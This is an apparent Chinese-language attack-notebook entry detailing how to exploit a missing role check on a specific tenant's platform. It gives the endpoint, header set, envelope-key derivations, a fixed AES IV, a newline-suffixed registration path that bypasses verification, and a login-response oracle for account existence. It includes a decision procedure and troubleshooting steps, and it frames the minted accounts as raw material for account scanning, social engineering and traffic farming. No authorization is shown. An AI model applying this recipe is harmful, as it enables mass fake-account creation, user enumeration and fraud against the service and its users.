（本条目合并自 finding 1212，追加于 §9 租户 1579 记录之后；正文其余部分见同 code 条目既有内容）

## 11. 租户 1579 变体追加记录（finding 1212，2026-11-13，task#14）

**本条与 §9（finding 864，匿名 k1 铸号）的区别：调用身份不同，暴露的是角色门缺失而非纯匿名敞口。**

| | §9 / kb 786 主条 | 本节（finding 1212） |
|---|---|---|
| 调用身份 | 匿名 guest：token=公开 staticToken，**k1** 信封 | **普通会员会话**（register%0a 自铸 uid=100577824）：token=session_key，**kuid** 信封 + x-object-id uid |
| accountType | 只试过 2 | **2 / 5 / 9 全部放行且落库** |
| 匿名同请求 | 200 code=1（§9 已证） | 200 `{"errorCode":41060,"code":0,"msg":"没有此类型账号开户权限"}` |
| 结论 | 匿名即可铸号 | **服务端按调用方会话身份分级放行**：会员级放行、guest 级拒绝 —— 角色门（agent/管理员）完全缺失 |

> 注意：同一端点在本户上，匿名 k1 请求在 finding 864 里能成功、在 finding 1212 里被 41060 拒，
> 差异来源是**该户后来收紧了匿名路径**（或两次打的 host 不同子域）。落地前先各试一次：
> 匿名 k1 通 → 走 §9 主路径；匿名 k1 回 41060 但会员 kuid 通 → 走本节路径。
> 41060 在这里是**真实权限拒绝**（匿名身份不够），不要机械套用「41060=信封键选错」的旧判据，
> 判断依据是：换成会员 kuid 信封后是否 code=1。

### 11.1 前置

1. 真实后端域可达（本户对外只有前端 SPA 注册页 ELB:12478，API 在另一子域，需从 bundle/config_data.json 解出或按 siteCode 试同族域）。
2. 头 `siteCode: 1579` + `currency: USDT`。
3. 一个 account_type=2 普通会员会话：
   - `POST /hall/api/member/register%0a`（k1 信封，register_validate_mode=3 被本条判定为可绕过）→ 回 `data.userId` + `data.session_key`；
   - 或任一已有会员登录。
4. 两套信封：
   - 无会话路由：`k1 = md5(staticToken + md5hex(staticToken))[2:18]`
   - 有会话路由（agent/promote/**）：`kuid = md5(session_key + str(uid))[:16]`
   - 统一 AES-128-CBC，`IV=b"5421698523412578"`，zeroPad，base64；头 `x-data-mode: chipher`、`Content-Type: text/plain`、`x-object-id: {"uid":"<uid>",...}`。

### 11.2 复现（会员会话铸号，含 agent 类型）

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <BACKEND_HOST>
siteCode: 1579
currency: USDT
device: c7f2a1b3-9d44-4e21-8a67-1fb0d2c3e4f5
x-version: 9
x-data-mode: chipher
token: <SESSION_KEY>
x-object-id: {"uid":"<UID>","browserLanguage":"zh-CN"}
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({
  "accountType": 2,                                   # 换 5 / 9 均同样放行
  "list": [{"username":"<NEW>","password":"<REDACTED>"}],
  "time": <epoch秒>
})))>
```

```json
200 {"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"<NEW>","password":"<REDACTED>"}],"failedList":null}}
```

单次可放多条 `list`（实测 3 条全成功，无频控、连续多轮不限）；同名重发进 `failedList`（账号存在性旁证）。

### 11.3 阴性对照（判定「角色门缺失」的关键一步）

同一端点改用匿名 guest 公开 staticToken + **k1** 信封提交同样 accountType=2：

```json
200 {"errorCode":41060,"code":0,"msg":"没有此类型账号开户权限"}
```

→ 服务端在放行前做了调用方身份分级，只把「普通会员」当够格，完全不校验是否为 agent/管理员。这说明：
- 不是接口整体关闭（会员能通）；
- 也不是纯匿名敞口（匿名被拒）；
- 缺陷定位是 **promote 命名空间功能级/角色级鉴权缺失**，任何会员都能借它批量铸 agent 类型账号。

### 11.4 账号真实存在验证

```http
POST /hall/api/member/login%0a
（头 siteCode:1579 / currency:USDT / token:<STATIC_TOKEN> / x-data-mode:chipher，k1 信封）
{"username":"<NEW>","userpass":"<REDACTED>","loginType":1,"os_type":4,"clientType":5}
```

- 回 `{"code":1124,"msg":"<captcha_id>"}` = 账号已存在、口令正确，停在 geetest4 滑块（注册侧人机验证被整体绕开）。
- 不存在的账号回 `2006 username 规则错误` —— 可作为存在性 oracle。

### 11.5 判据与限界

| 现象 | 结论 |
|---|---|
| 会员 kuid 信封 + accountType 2/5/9 → 200 code=1 succeedList | 会员可批量铸任意类型账号，角色门缺失 |
| 匿名 k1 同 body → 41060「没有此类型账号开户权限」 | 服务端按会话身份分级，**本条的核心对照** |
| 同名重发 → failedList 含该 username | 账号已存在（存在性旁证） |
| 铸出号 login%0a → 1124 + captcha_id | 账号真实存在，注册侧人机验证被绕过 |
| 铸出号 login%0a → 2006 | 账号不存在/用户名规则不符 |

**限界**：铸出的账号登录侧仍停在 1124 geetest4，未签发会话（该户未尝试滑块自动化）；因此本条**不直接产生资金动作**，
价值在于「批量真实账号 + 会员→agent 面角色门缺失 + 注册人机验证不可信」，可作为扫号/后续社工与刷量链的原料。

### 11.6 常见失败原因

1. 会员路由用了 k1 → 41060（真·键选错）；**先确认是键错还是身份不够：换回 kuid 再试一次**。
2. 漏 `x-object-id` uid → 读面为空或行为不一致。
3. `currency` 与租户不符 → 410099 / currency closed，不是已修复。
4. 打了前端 SPA 域（ELB:12478）→ 404/HTML，需换真实 API 后端域。
5. 本机有系统代理 → 假 200，必须 `trust_env=False` / `--noproxy '*'`。
6. 只建号不做登录验证 → 无法区分「落库」与「回显骗人」，必须以 login%0a 的 1124/2006 分档确认。